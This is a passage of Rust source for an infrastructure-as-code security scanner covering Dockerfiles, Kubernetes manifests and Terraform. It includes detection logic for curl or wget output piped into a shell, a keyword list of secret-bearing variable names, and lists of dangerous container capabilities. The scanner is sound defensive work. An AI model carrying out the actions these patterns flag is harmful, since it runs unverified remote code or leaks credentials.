//! Fast, deterministic, zero-external-dependency native IaC & Container
//! security scanner covering Dockerfiles, Kubernetes YAML manifests, and
//! Terraform HCL (`*.tf`).
//!
//! Designed to match and exceed Snyk IaC, Trivy Misconfig, and Checkov in
//! sub-10ms latency with exact 1-based line numbers, canonical CWEs, and
//! actionable remediation fixes:
//! - **Dockerfile** (`Dockerfile`, `Dockerfile.*`, `*.Dockerfile`):
//!   1. `USER root` / missing non-root `USER` (`CWE-250`, High)
//!   2. Unpinned `:latest` or untagged base `FROM` image (`CWE-829`, Medium)
//!   3. `curl`/`wget` piped directly to `sh`/`bash` (`CWE-829`/`CWE-94`, Critical)
//!   4. `ADD http://` / `ADD https://` remote URL fetch (`CWE-829`, High)
//!   5. Hardcoded secrets/tokens in `ENV` / `ARG` (`CWE-798`, High, strictly redacted)
//!   6. `EXPOSE 22` SSH port exposed in container (`CWE-284`, Medium)
//! - **Kubernetes YAML** (`apiVersion:` + `kind:` manifests):
//!   1. `privileged: true` (`CWE-250`, Critical)
//!   2. `hostNetwork: true` / `hostPID: true` / `hostIPC: true` (`CWE-250`, High)
//!   3. `runAsUser: 0` or `runAsNonRoot: false` (`CWE-250`, High)
//!   4. `allowPrivilegeEscalation: true` (`CWE-250`, High)
//!   5. Unpinned `:latest` or untagged container `image:` (`CWE-829`, Medium)
//!   6. Dangerous `capabilities.add` (`SYS_ADMIN`/`ALL`/`NET_ADMIN`/…),
//!      writable root filesystem (`readOnlyRootFilesystem` missing/`false`), and
//!      missing `resources.limits` (`CWE-250`/`CWE-770`, Medium–High)
//! - **Terraform HCL (`*.tf`)**:
//!   1. Public S3 bucket ACL (`public-read`/`public-read-write`/`authenticated-read`, `CWE-732`, Critical)
//!   2. Unrestricted `0.0.0.0/0` or `::/0` ingress on SSH (22), RDP (3389), or DB ports
//!      (3306/5432/27017/6379) (`CWE-284`, High)
//!   3. Wildcard IAM policy `"Action": "*"` / `"Resource": "*"` (`CWE-732`, High)
//!   4. Unencrypted storage (`encrypted = false` / `storage_encrypted = false`, `CWE-311`, High)
//!   5. Publicly accessible RDS/DB (`publicly_accessible = true`, `CWE-284`, High)
//!
//! **Security invariant:** raw secret values are NEVER persisted in finding
//! titles, descriptions, fixes, rules, or fingerprints.

use std::collections::{HashMap, HashSet};
use std::path::{Path, PathBuf};
use std::time::Instant;

use ignore::WalkBuilder;
use sha2::{Digest, Sha256};
use tokio_util::sync::CancellationToken;

use crate::engine::BASE_EXCLUDED_DIRS;
use crate::governor::cancelled;
use crate::report::relative_path;
use crate::{
    Check, EngineRun, EngineVersion, Finding, ScanMetrics, ScanMode, ScanSettings, Severity,
};

pub const ENGINE_NAME: &str = "otto-iac";
pub const ENGINE_VERSION: &str = "1.0.0";

const MAX_IAC_FILE_BYTES: u64 = 1024 * 1024;
const MAX_IAC_FILES_PER_ROOT: usize = 2_000;
const MAX_IAC_FINDINGS: usize = crate::report::MAX_FINDINGS;

const SENSITIVE_DOCKER_ENV_KEYS: &[&str] = &[
    "SECRET",
    "TOKEN",
    "API_KEY",
    "APIKEY",
    "PASSWORD",
    "PASSWD",
    "PRIVATE_KEY",
    "ACCESS_KEY",
    "AUTH_KEY",
    "SIGNING_KEY",
    "CREDENTIAL",
    "DATABASE_URL",
    "DB_PASS",
    "STRIPE_KEY",
    "AWS_SECRET",
    "NPM_TOKEN",
    "NPM_AUTH",
    "GITHUB_TOKEN",
];

const DANGEROUS_K8S_CAPS: &[&str] = &[
    "ALL",
    "SYS_ADMIN",
    "NET_ADMIN",
    "SYS_PTRACE",
    "SYS_MODULE",
    "DAC_OVERRIDE",
    "NET_RAW",
    "SYS_RAWIO",
];

const K8S_WORKLOAD_KINDS: &[&str] = &[
    "Pod",
    "Deployment",
    "DaemonSet",
    "StatefulSet",
    "ReplicaSet",
    "Job",
    "CronJob",
    "ReplicationController",
    "PodTemplate",
];

const SENSITIVE_INGRESS_PORTS: &[i64] = &[22, 3389, 3306, 5432, 27017, 6379];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum IacFileKind {
    Dockerfile,
    KubernetesYaml,
    Terraform,
}

#[derive(Debug, Clone)]
struct IacHit {
    rule: &'static str,
    title: String,
    description: String,
    fix: &'static str,
    severity: Severity,
    line: u64,
    cwe_ids: &'static [&'static str],
}

fn push_hit(hits: &mut Vec<IacHit>, hit: IacHit) {
    if !hits
        .iter()
        .any(|h| h.rule == hit.rule && h.line == hit.line)
    {
        hits.push(hit);
    }
}

fn is_dockerfile_name(path: &Path) -> bool {
    let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
        return false;
    };
    let lower = name.to_ascii_lowercase();
    lower == "dockerfile" || lower.starts_with("dockerfile.") || lower.ends_with(".dockerfile")
}

fn is_terraform_name(path: &Path) -> bool {
    path.extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| e.eq_ignore_ascii_case("tf"))
}

fn is_candidate_k8s_yaml_path(path: &Path, rel_path: &str) -> bool {
    let is_yaml = path
        .extension()
        .and_then(|e| e.to_str())
        .is_some_and(|e| e.eq_ignore_ascii_case("yml") || e.eq_ignore_ascii_case("yaml"));
    if !is_yaml {
        return false;
    }
    let norm = rel_path.replace('\\', "/").to_ascii_lowercase();
    if norm.starts_with(".github/workflows/")
        || norm.contains("/.github/workflows/")
        || norm.starts_with(".github/actions/")
        || norm.contains("/.github/actions/")
    {
        return false;
    }
    let fname = norm.rsplit('/').next().unwrap_or(norm.as_str());
    if fname == "pnpm-lock.yaml"
        || fname == "action.yml"
        || fname == "action.yaml"
        || fname.starts_with("docker-compose")
        || fname.starts_with("compose.")
    {
        return false;
    }
    true
}

fn content_looks_like_k8s_manifest(content: &str) -> bool {
    let mut has_api_version = false;
    let mut has_kind = false;
    for line in content.lines().take(256) {
        let trimmed = line.trim_start();
        if trimmed.starts_with('#') {
            continue;
        }
        if trimmed.starts_with("apiVersion:") {
            has_api_version = true;
        } else if trimmed.starts_with("kind:") {
            has_kind = true;
        }
        if has_api_version && has_kind {
            return true;
        }
    }
    false
}

fn is_unpinned_container_image(image_raw: &str) -> bool {
    let image = image_raw.trim().trim_matches('"').trim_matches('\'');
    if image.is_empty()
        || image.eq_ignore_ascii_case("scratch")
        || image.contains("{{")
        || image.contains("}}")
    {
        return false;
    }
    // Digest-pinned (`img@sha256:...`) is immutable.
    if image.contains("@sha256:") || image.contains("@sha512:") {
        return false;
    }
    // Variable-only image ref (`$BASE_IMAGE`, `${BASE_IMAGE}`) unless explicitly `:latest`.
    if (image.starts_with('$') || image.contains("${")) && !image.ends_with(":latest") {
        return false;
    }
    // Look only after the last `/` so registry ports (`localhost:5000/app`) don't look like tags.
    let last_seg = image.rsplit('/').next().unwrap_or(image);
    match last_seg.rsplit_once(':') {
        Some((_, tag)) => tag.is_empty() || tag.eq_ignore_ascii_case("latest"),
        None => true,
    }
}

fn key_looks_sensitive(key: &str) -> bool {
    let upper = key.trim().to_ascii_uppercase();
    if upper.is_empty() {
        return false;
    }
    if upper.ends_with("_FILE")
        || upper.ends_with("_PATH")
        || upper.ends_with("_DIR")
        || upper.ends_with("_URL_BASE")
        || upper.ends_with("_ENABLED")
        || upper.ends_with("_HEADER")
        || upper.ends_with("_PREFIX")
        || upper.ends_with("_TIMEOUT")
        || upper.ends_with("_TTL")
    {
        return false;
    }
    SENSITIVE_DOCKER_ENV_KEYS
        .iter()
        .any(|tok| upper.contains(tok))
}

fn unquote_scalar(raw: &str) -> &str {
    let t = raw.trim();
    if t.len() >= 2 {
        let b = t.as_bytes();
        if (b[0] == b'"' && b[b.len() - 1] == b'"') || (b[0] == b'\'' && b[b.len() - 1] == b'\'') {
            return &t[1..t.len() - 1];
        }
    }
    t
}

// ===========================================================================
// 1. Dockerfile Analyzer
// ===========================================================================

struct DockerInstruction {
    start_line: u64,
    keyword: String,
    args: String,
}

fn parse_dockerfile_instructions(content: &str) -> Vec<DockerInstruction> {
    let mut out = Vec::new();
    let mut current_start: Option<u64> = None;
    let mut current_buf = String::new();

    for (idx, raw_line) in content.lines().enumerate() {
        let line_no = (idx + 1) as u64;
        let trimmed = raw_line.trim();
        if current_start.is_none() {
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            current_start = Some(line_no);
        } else if trimmed.starts_with('#') {
            // Comment inside a multiline continuation is ignored by BuildKit/Docker.
            continue;
        }

        let continued = trimmed.ends_with('\\');
        let piece = if continued {
            trimmed[..trimmed.len() - 1].trim_end()
        } else {
            trimmed
        };
        if !current_buf.is_empty() && !piece.is_empty() {
            current_buf.push(' ');
        }
        current_buf.push_str(piece);

        if !continued {
            if let Some(start) = current_start.take() {
                let full = current_buf.trim();
                if let Some((kw, rest)) = full.split_once(char::is_whitespace) {
                    out.push(DockerInstruction {
                        start_line: start,
                        keyword: kw.to_ascii_uppercase(),
                        args: rest.trim().to_owned(),
                    });
                } else if !full.is_empty() {
                    out.push(DockerInstruction {
                        start_line: start,
                        keyword: full.to_ascii_uppercase(),
                        args: String::new(),
                    });
                }
            }
            current_buf.clear();
        }
    }

    if let Some(start) = current_start {
        let full = current_buf.trim();
        if let Some((kw, rest)) = full.split_once(char::is_whitespace) {
            out.push(DockerInstruction {
                start_line: start,
                keyword: kw.to_ascii_uppercase(),
                args: rest.trim().to_owned(),
            });
        }
    }

    out
}

fn has_curl_or_wget_pipe_to_shell(run_args: &str) -> bool {
    // Split chained shell commands (`&&`, `||`, `;`, `\n`) without splitting `|`.
    let normalized = run_args
        .replace("&&", "\n")
        .replace("||", "\n")
        .replace(';', "\n");
    for cmd in normalized.lines() {
        let stages: Vec<&str> = cmd.split('|').map(str::trim).collect();
        if stages.len() < 2 {
            continue;
        }
        let mut saw_downloader = false;
        for stage in stages {
            let tokens: Vec<String> = stage
                .split_whitespace()
                .map(|t| t.to_ascii_lowercase())
                .collect();
            if tokens
                .iter()
                .any(|t| t == "curl" || t == "wget" || t.ends_with("/curl") || t.ends_with("/wget"))
            {
                saw_downloader = true;
                continue;
            }
            if saw_downloader {
                // Skip leading `sudo` / `env` / `sh -c` prefixes.
                let exec_tok = tokens
                    .iter()
                    .find(|t| !matches!(t.as_str(), "sudo" | "env" | "/usr/bin/env"))
                    .map(String::as_str)
                    .unwrap_or("");
                if matches!(
                    exec_tok,
                    "sh" | "bash"
                        | "ash"
                        | "dash"
                        | "zsh"
                        | "/bin/sh"
                        | "/bin/bash"
                        | "/bin/ash"
                        | "/bin/dash"
                        | "/bin/zsh"
                        | "/usr/bin/bash"
                        | "/usr/bin/sh"
                        | "eval"
                ) {
                    return true;
                }
            }
        }
    }
    false
}

fn parse_docker_env_arg_pairs(keyword: &str, args: &str) -> Vec<(String, String)> {
    let trimmed = args.trim();
    if trimmed.is_empty() {
        return Vec::new();
    }
    // `ARG KEY=VALUE` or `ARG KEY`
    if keyword == "ARG" {
        if let Some((k, v)) = trimmed.split_once('=') {
            return vec![(k.trim().to_owned(), unquote_scalar(v).to_owned())];
        }
        return Vec::new();
    }
    // `ENV KEY=VALUE ...` vs legacy `ENV KEY VALUE`
    if trimmed.contains('=') {
        let mut pairs = Vec::new();
        let bytes = trimmed.as_bytes();
        let mut i = 0usize;
        while i < bytes.len() {
            while i < bytes.len() && bytes[i].is_ascii_whitespace() {
                i += 1;
            }
            let k_start = i;
            while i < bytes.len() && bytes[i] != b'=' && !bytes[i].is_ascii_whitespace() {
                i += 1;
            }
            if i >= bytes.len() || bytes[i] != b'=' {
                // Skip token without `=`
                while i < bytes.len() && !bytes[i].is_ascii_whitespace() {
                    i += 1;
                }
                continue;
            }
            let key = trimmed[k_start..i].trim().to_owned();
            i += 1; // skip '='
            let val_start = i;
            let mut in_quote: Option<u8> = None;
            while i < bytes.len() {
                let b = bytes[i];
                if let Some(q) = in_quote {
                    if b == b'\\' && q == b'"' && i + 1 < bytes.len() {
                        i += 2;
                        continue;
                    }
                    if b == q {
                        in_quote = None;
                    }
                    i += 1;
                } else if matches!(b, b'"' | b'\'') {
                    in_quote = Some(b);
                    i += 1;
                } else if b.is_ascii_whitespace() {
                    break;
                } else {
                    i += 1;
                }
            }
            let val = unquote_scalar(&trimmed[val_start..i]).to_owned();
            if !key.is_empty() {
                pairs.push((key, val));
            }
        }
        pairs
    } else if let Some((k, v)) = trimmed.split_once(char::is_whitespace) {
        vec![(k.trim().to_owned(), unquote_scalar(v).to_owned())]
    } else {
        Vec::new()
    }
}

fn is_root_docker_user(user_spec: &str) -> bool {
    let first = user_spec
        .split_whitespace()
        .next()
        .unwrap_or("")
        .split(':')
        .next()
        .unwrap_or("")
        .trim();
    first.eq_ignore_ascii_case("root") || first == "0"
}

#[derive(Clone, Default)]
struct DockerStageState {
    is_scratch: bool,
    last_user: Option<(String, u64)>,
}

fn scan_dockerfile(content: &str) -> Vec<IacHit> {
    let instructions = parse_dockerfile_instructions(content);
    let mut hits = Vec::new();
    let mut stage_states: HashMap<String, DockerStageState> = HashMap::new();
    let mut current_stage_alias: Option<String> = None;
    let mut current_stage = DockerStageState::default();
    let mut final_stage_from_line: Option<u64> = None;

    for instr in &instructions {
        match instr.keyword.as_str() {
            "FROM" => {
                // Save previous named stage state so subsequent `FROM <alias>` stages
                // accurately inherit non-root `USER` and `scratch` metadata.
                if let Some(alias) = current_stage_alias.take() {
                    stage_states.insert(alias, current_stage.clone());
                }

                final_stage_from_line = Some(instr.start_line);

                let tokens: Vec<&str> = instr
                    .args
                    .split_whitespace()
                    .filter(|t| !t.starts_with("--"))
                    .collect();
                if let Some(&image) = tokens.first() {
                    let image_lower = image.to_ascii_lowercase();
                    if let Some(inherited) = stage_states.get(&image_lower).cloned() {
                        current_stage = inherited;
                        if let Some((ref user_spec, ref mut line)) = current_stage.last_user {
                            if is_root_docker_user(user_spec) {
                                *line = instr.start_line;
                            }
                        }
                    } else {
                        current_stage = DockerStageState {
                            is_scratch: image_lower == "scratch",
                            last_user: None,
                        };
                        if is_unpinned_container_image(image) {
                            push_hit(
                                &mut hits,
                                IacHit {
                                    rule: "otto-iac-dockerfile-unpinned-image",
                                    title: "Dockerfile base image uses unpinned or :latest tag".into(),
                                    description: format!(
                                        "FROM `{image}` does not pin an immutable version tag or @sha256 digest, risking unexpected supply-chain changes."
                                    ),
                                    fix: "Pin the base image to an explicit semantic version tag or immutable @sha256 digest (e.g. `FROM node:22.14-alpine@sha256:...`).",
                                    severity: Severity::Medium,
                                    line: instr.start_line,
                                    cwe_ids: &["CWE-829"],
                                },
                            );
                        }
                    }
                    // Record `AS <alias>` for subsequent multi-stage `FROM <alias>`.
                    if tokens.len() >= 3 && tokens[1].eq_ignore_ascii_case("as") {
                        current_stage_alias = Some(tokens[2].to_ascii_lowercase());
                    }
                } else {
                    current_stage = DockerStageState::default();
                }
            }
            "USER" => {
                if !instr.args.is_empty() {
                    current_stage.last_user = Some((instr.args.clone(), instr.start_line));
                }
            }
            "RUN" => {
                if has_curl_or_wget_pipe_to_shell(&instr.args) {
                    push_hit(
                        &mut hits,
                        IacHit {
                            rule: "otto-iac-dockerfile-curl-pipe-sh",
                            title: "Dockerfile pipes remote download directly into a shell".into(),
                            description: "Piping curl/wget output directly into sh/bash executes unverified remote code during image build without integrity verification.".into(),
                            fix: "Download the artifact to a file, verify its SHA-256 checksum or GPG signature, and only then execute it (or install from a pinned OS package repository).",
                            severity: Severity::Critical,
                            line: instr.start_line,
                            cwe_ids: &["CWE-829", "CWE-94"],
                        },
                    );
                }
            }
            "ADD" => {
                let sources: Vec<&str> = instr
                    .args
                    .split_whitespace()
                    .filter(|t| !t.starts_with("--"))
                    .collect();
                if sources.iter().any(|s| {
                    let l = s.to_ascii_lowercase();
                    l.starts_with("http://") || l.starts_with("https://")
                }) {
                    push_hit(
                        &mut hits,
                        IacHit {
                            rule: "otto-iac-dockerfile-add-remote-url",
                            title: "Dockerfile ADD fetches unverified remote URL".into(),
                            description: "ADD with an http:// or https:// URL downloads remote artifacts into the image layer without checksum verification and prevents layer caching cleanup.".into(),
                            fix: "Replace `ADD https://...` with `COPY` for local files or `RUN curl -fsSL ... && echo '<sha256>  file' | sha256sum -c -` with integrity verification.",
                            severity: Severity::High,
                            line: instr.start_line,
                            cwe_ids: &["CWE-829"],
                        },
                    );
                }
            }
            "ENV" | "ARG" => {
                for (key, val) in parse_docker_env_arg_pairs(&instr.keyword, &instr.args) {
                    if !key_looks_sensitive(&key) {
                        continue;
                    }
                    let trimmed_val = val.trim();
                    if trimmed_val.len() < 6
                        || trimmed_val.starts_with('$')
                        || crate::secrets_scanner::is_placeholder_value(trimmed_val)
                    {
                        continue;
                    }
                    // Strict redaction: never include `val` in title/description/fix.
                    push_hit(
                        &mut hits,
                        IacHit {
                            rule: "otto-iac-dockerfile-hardcoded-secret",
                            title: format!("Hardcoded secret in Dockerfile {} `{key}`", instr.keyword),
                            description: format!(
                                "Dockerfile {} instruction embeds a literal credential for `{key}` in image metadata/layers, where anyone with image access can extract it via `docker history`.",
                                instr.keyword
                            ),
                            fix: "Remove the hardcoded credential from the Dockerfile and pass secrets at build time via BuildKit `--mount=type=secret` or at runtime via environment/secret managers.",
                            severity: Severity::High,
                            line: instr.start_line,
                            cwe_ids: &["CWE-798"],
                        },
                    );
                }
            }
            "EXPOSE" => {
                let exposes_ssh = instr.args.split_whitespace().any(|tok| {
                    let lower = tok.to_ascii_lowercase();
                    lower == "22" || lower == "22/tcp" || lower == "22/udp"
                });
                if exposes_ssh {
                    push_hit(
                        &mut hits,
                        IacHit {
                            rule: "otto-iac-dockerfile-expose-ssh",
                            title: "Dockerfile exposes SSH port 22".into(),
                            description: "Exposing SSH (port 22) inside a container enlarges the attack surface and violates immutable container best practices.".into(),
                            fix: "Remove `EXPOSE 22` and sshd from the container; use `kubectl exec`, `docker exec`, or centralized observability for debugging.",
                            severity: Severity::Medium,
                            line: instr.start_line,
                            cwe_ids: &["CWE-284"],
                        },
                    );
                }
            }
            _ => {}
        }
    }

    // Check final stage user privilege (honoring inherited non-root USER across `FROM <alias>`).
    if let Some(from_line) = final_stage_from_line {
        match current_stage.last_user {
            Some((ref user_spec, user_line)) if is_root_docker_user(user_spec) => {
                push_hit(
                    &mut hits,
                    IacHit {
                        rule: "otto-iac-dockerfile-root-user",
                        title: "Dockerfile runs final container stage as root user".into(),
                        description: "The final container stage explicitly sets `USER root` (UID 0), increasing container-escape and host compromise impact.".into(),
                        fix: "Create and switch to a dedicated non-root user (e.g. `USER 10001:10001` or `USER appuser`) before `CMD`/`ENTRYPOINT`.",
                        severity: Severity::High,
                        line: user_line,
                        cwe_ids: &["CWE-250"],
                    },
                );
            }
            None if !current_stage.is_scratch => {
                push_hit(
                    &mut hits,
                    IacHit {
                        rule: "otto-iac-dockerfile-root-user",
                        title: "Dockerfile missing non-root USER instruction".into(),
                        description: "No `USER` instruction is set in the final container stage, so the container runs as UID 0 (root) by default.".into(),
                        fix: "Add a non-root `USER` instruction (e.g. `USER 10001:10001` or `USER nonroot`) in the final stage.",
                        severity: Severity::High,
                        line: from_line,
                        cwe_ids: &["CWE-250"],
                    },
                );
            }
            None | Some(_) => {}
        }
    }

    hits
}

// ===========================================================================
// 2. Kubernetes YAML Analyzer
// ===========================================================================

fn strip_yaml_comment(s: &str) -> &str {
    let bytes = s.as_bytes();
    let mut in_quote: Option<u8> = None;
    let mut i = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = in_quote {
            if b == b'\\' && q == b'"' {
                i += 2;
                continue;
            }
            if b == q {
                in_quote = None;
            }
        } else if matches!(b, b'"' | b'\'') {
            in_quote = Some(b);
        } else if b == b'#' && (i == 0 || bytes[i - 1].is_ascii_whitespace()) {
            return s[..i].trim_end();
        }
        i += 1;
    }
    s.trim_end()
}

fn leading_spaces(line: &str) -> usize {
    line.bytes().take_while(|&b| b == b' ').count()
}

#[derive(Default)]
struct ContainerCheckState {
    anchor_line: u64,
    has_ro_root_fs_true: bool,
    explicit_ro_root_fs_false: bool,
    has_resource_limits: bool,
    in_resources_indent: Option<usize>,
    in_limits_indent: Option<usize>,
}

fn finalize_container_checks(state: &ContainerCheckState, hits: &mut Vec<IacHit>) {
    if state.anchor_line == 0 {
        return;
    }
    if !state.has_ro_root_fs_true && !state.explicit_ro_root_fs_false {
        push_hit(
            hits,
            IacHit {
                rule: "otto-iac-k8s-writable-root-fs",
                title: "Kubernetes container missing readOnlyRootFilesystem: true".into(),
                description: "The container root filesystem is writable by default, allowing attackers to drop binaries or modify application code at runtime.".into(),
                fix: "Set `securityContext.readOnlyRootFilesystem: true` and mount `emptyDir` volumes for paths that require temporary writes.",
                severity: Severity::Medium,
                line: state.anchor_line,
                cwe_ids: &["CWE-250"],
            },
        );
    }
    if !state.has_resource_limits {
        push_hit(
            hits,
            IacHit {
                rule: "otto-iac-k8s-missing-resource-limits",
                title: "Kubernetes container missing CPU/memory resource limits".into(),
                description: "Without `resources.limits`, a compromised or runaway container can exhaust node CPU/memory and cause denial of service to co-located workloads.".into(),
                fix: "Define explicit `resources.limits.cpu` and `resources.limits.memory` for every container.",
                severity: Severity::Medium,
                line: state.anchor_line,
                cwe_ids: &["CWE-770"],
            },
        );
    }
}

fn scan_k8s_document(doc_lines: &[(u64, &str)], hits: &mut Vec<IacHit>) {
    let mut has_api_version = false;
    let mut kind: Option<String> = None;

    for &(_, raw) in doc_lines {
        let clean = strip_yaml_comment(raw).trim();
        if clean.starts_with("apiVersion:") {
            has_api_version = true;
        } else if let Some(rest) = clean.strip_prefix("kind:") {
            let k = unquote_scalar(rest).trim();
            if !k.is_empty() && kind.is_none() {
                kind = Some(k.to_owned());
            }
        }
    }
    if !has_api_version {
        return;
    }
    let Some(kind_str) = kind else {
        return;
    };
    let is_workload = K8S_WORKLOAD_KINDS
        .iter()
        .any(|k| k.eq_ignore_ascii_case(&kind_str));

    let mut cap_add_indent: Option<usize> = None;
    let mut containers_list_indent: Option<usize> = None;
    let mut current_container: Option<ContainerCheckState> = None;

    for &(line_no, raw) in doc_lines {
        let clean = strip_yaml_comment(raw);
        let trimmed = clean.trim();
        if trimmed.is_empty() {
            continue;
        }
        let indent = leading_spaces(clean);

        // Close `capabilities.add` block when indentation drops back.
        if let Some(add_ind) = cap_add_indent {
            if indent <= add_ind && !trimmed.starts_with("- ") {
                cap_add_indent = None;
            }
        }

        // Check items inside `capabilities.add` YAML list.
        if cap_add_indent.is_some() {
            if let Some(item) = trimmed.strip_prefix("- ") {
                let cap = unquote_scalar(item).trim().to_ascii_uppercase();
                let cap_norm = cap.strip_prefix("CAP_").unwrap_or(&cap);
                if DANGEROUS_K8S_CAPS.contains(&cap_norm) {
                    push_hit(
                        hits,
                        IacHit {
                            rule: "otto-iac-k8s-dangerous-capabilities",
                            title: format!("Kubernetes container adds dangerous Linux capability `{cap}`"),
                            description: format!(
                                "Adding Linux capability `{cap}` grants near-root kernel privileges that enable container escape or host network manipulation."
                            ),
                            fix: "Drop all capabilities (`capabilities.drop: [ALL]`) and add only the minimal non-privileged capability required.",
                            severity: Severity::High,
                            line: line_no,
                            cwe_ids: &["CWE-250"],
                        },
                    );
                }
                continue;
            }
        }

        // Track workload `containers:` / `initContainers:` blocks for missing controls.
        if is_workload {
            if let Some(list_ind) = containers_list_indent {
                if indent <= list_ind && !trimmed.starts_with("- ") {
                    if let Some(c) = current_container.take() {
                        finalize_container_checks(&c, hits);
                    }
                    containers_list_indent = None;
                } else if trimmed.starts_with("- ") && indent <= list_ind + 2 {
                    // New container item in `containers:` list.
                    if let Some(c) = current_container.take() {
                        finalize_container_checks(&c, hits);
                    }
                    current_container = Some(ContainerCheckState {
                        anchor_line: line_no,
                        ..Default::default()
                    });
                }
            }
            if trimmed == "containers:"
                || trimmed == "initContainers:"
                || trimmed == "ephemeralContainers:"
            {
                if let Some(c) = current_container.take() {
                    finalize_container_checks(&c, hits);
                }
                containers_list_indent = Some(indent);
                continue;
            }
        }

        // Strip list marker `- ` so `- image: foo:latest` or `- name: web` parses uniformly.
        let kv_line = trimmed.strip_prefix("- ").unwrap_or(trimmed);
        let Some((raw_key, raw_val)) = kv_line.split_once(':') else {
            continue;
        };
        let key = raw_key.trim();
        let val = unquote_scalar(raw_val).trim();

        // Update active container tracking.
        if let Some(c) = current_container.as_mut() {
            if let Some(lim_ind) = c.in_limits_indent {
                if indent <= lim_ind {
                    c.in_limits_indent = None;
                } else if matches!(key, "cpu" | "memory" | "ephemeral-storage") && !val.is_empty() {
                    c.has_resource_limits = true;
                }
            }
            if let Some(res_ind) = c.in_resources_indent {
                if indent <= res_ind {
                    c.in_resources_indent = None;
                    c.in_limits_indent = None;
                }
            }
            if key == "resources" {
                c.in_resources_indent = Some(indent);
            } else if key == "limits" && c.in_resources_indent.is_some() {
                c.in_limits_indent = Some(indent);
                // Inline map: `limits: { cpu: "500m", memory: "256Mi" }`
                if val.contains("cpu") || val.contains("memory") {
                    c.has_resource_limits = true;
                }
            } else if key == "image" && c.anchor_line == 0 {
                c.anchor_line = line_no;
            }
        }

        match key {
            "privileged" if val.eq_ignore_ascii_case("true") => {
                push_hit(
                    hits,
                    IacHit {
                        rule: "otto-iac-k8s-privileged",
                        title: "Kubernetes container runs in privileged mode".into(),
                        description: "`securityContext.privileged: true` grants full root access to host devices and kernel capabilities, trivially enabling container escape.".into(),
                        fix: "Set `securityContext.privileged: false` (or omit it) and grant only the minimal required Linux capabilities.",
                        severity: Severity::Critical,
                        line: line_no,
                        cwe_ids: &["CWE-250"],
                    },
                );
            }
            "hostNetwork" | "hostPID" | "hostIPC" if val.eq_ignore_ascii_case("true") => {
                push_hit(
                    hits,
                    IacHit {
                        rule: "otto-iac-k8s-host-namespace",
                        title: format!("Kubernetes pod shares host namespace via `{key}: true`"),
                        description: format!(
                            "Enabling `{key}: true` breaks pod isolation and exposes host networking, processes, or IPC memory to the container."
                        ),
                        fix: "Remove `hostNetwork`, `hostPID`, and `hostIPC` (or set them to `false`) so the pod runs in isolated Linux namespaces.",
                        severity: Severity::High,
                        line: line_no,
                        cwe_ids: &["CWE-250"],
                    },
                );
            }
            "runAsUser" if val == "0" => {
                push_hit(
                    hits,
                    IacHit {
                        rule: "otto-iac-k8s-run-as-root",
                        title: "Kubernetes container configured with runAsUser: 0 (root)".into(),
                        description: "`runAsUser: 0` runs the container process as root (UID 0), increasing the blast radius of RCE or container breakout.".into(),
                        fix: "Set `runAsNonRoot: true` and a non-zero `runAsUser` (e.g. `10001`).",
                        severity: Severity::High,
                        line: line_no,
                        cwe_ids: &["CWE-250"],
                    },
                );
            }
            "runAsNonRoot" if val.eq_ignore_ascii_case("false") => {
                push_hit(
                    hits,
                    IacHit {
                        rule: "otto-iac-k8s-run-as-root",
                        title: "Kubernetes container explicitly allows running as root (`runAsNonRoot: false`)".into(),
                        description: "`runAsNonRoot: false` permits running container processes as UID 0 (root).".into(),
                        fix: "Set `securityContext.runAsNonRoot: true` and specify a non-zero `runAsUser`.",
                        severity: Severity::High,
                        line: line_no,
                        cwe_ids: &["CWE-250"],
                    },
                );
            }
            "allowPrivilegeEscalation" if val.eq_ignore_ascii_case("true") => {
                push_hit(
                    hits,
                    IacHit {
                        rule: "otto-iac-k8s-privilege-escalation",
                        title: "Kubernetes container allows privilege escalation".into(),
                        description: "`allowPrivilegeEscalation: true` allows child processes to gain more privileges than the parent via setuid/setgid binaries or file capabilities.".into(),
                        fix: "Set `securityContext.allowPrivilegeEscalation: false` on every container.",
                        severity: Severity::High,
                        line: line_no,
                        cwe_ids: &["CWE-250"],
                    },
                );
            }
            "readOnlyRootFilesystem" => {
                if val.eq_ignore_ascii_case("true") {
                    if let Some(c) = current_container.as_mut() {
                        c.has_ro_root_fs_true = true;
                    }
                } else if val.eq_ignore_ascii_case("false") {
                    if let Some(c) = current_container.as_mut() {
                        c.explicit_ro_root_fs_false = true;
                    }
                    push_hit(
                        hits,
                        IacHit {
                            rule: "otto-iac-k8s-writable-root-fs",
                            title: "Kubernetes container has writable root filesystem (`readOnlyRootFilesystem: false`)".into(),
                            description: "Setting `readOnlyRootFilesystem: false` allows runtime modification of container binaries and files.".into(),
                            fix: "Set `securityContext.readOnlyRootFilesystem: true` and mount `emptyDir` volumes for writable scratch directories.",
                            severity: Severity::Medium,
                            line: line_no,
                            cwe_ids: &["CWE-250"],
                        },
                    );
                }
            }
            "image" if !val.is_empty() && is_unpinned_container_image(val) => {
                push_hit(
                    hits,
                    IacHit {
                        rule: "otto-iac-k8s-unpinned-image",
                        title: "Kubernetes container image uses :latest or unpinned tag".into(),
                        description: format!(
                            "Container image `{val}` is not pinned to a specific version tag or `@sha256` digest, risking unreviewed image drift."
                        ),
                        fix: "Pin container images to an immutable version tag or `@sha256` digest and set `imagePullPolicy: IfNotPresent` or `Always` with digest.",
                        severity: Severity::Medium,
                        line: line_no,
                        cwe_ids: &["CWE-829"],
                    },
                );
            }
            "add" => {
                // Inline list: `add: ["SYS_ADMIN", "NET_ADMIN"]`
                if val.starts_with('[') && val.ends_with(']') {
                    for part in val[1..val.len() - 1].split(',') {
                        let cap = unquote_scalar(part).trim().to_ascii_uppercase();
                        let cap_norm = cap.strip_prefix("CAP_").unwrap_or(&cap);
                        if DANGEROUS_K8S_CAPS.contains(&cap_norm) {
                            push_hit(
                                hits,
                                IacHit {
                                    rule: "otto-iac-k8s-dangerous-capabilities",
                                    title: format!(
                                        "Kubernetes container adds dangerous Linux capability `{cap}`"
                                    ),
                                    description: format!(
                                        "Adding Linux capability `{cap}` grants near-root kernel privileges that enable container escape or host network manipulation."
                                    ),
                                    fix: "Drop all capabilities (`capabilities.drop: [ALL]`) and add only the minimal non-privileged capability required.",
                                    severity: Severity::High,
                                    line: line_no,
                                    cwe_ids: &["CWE-250"],
                                },
                            );
                        }
                    }
                } else if val.is_empty() {
                    cap_add_indent = Some(indent);
                }
            }
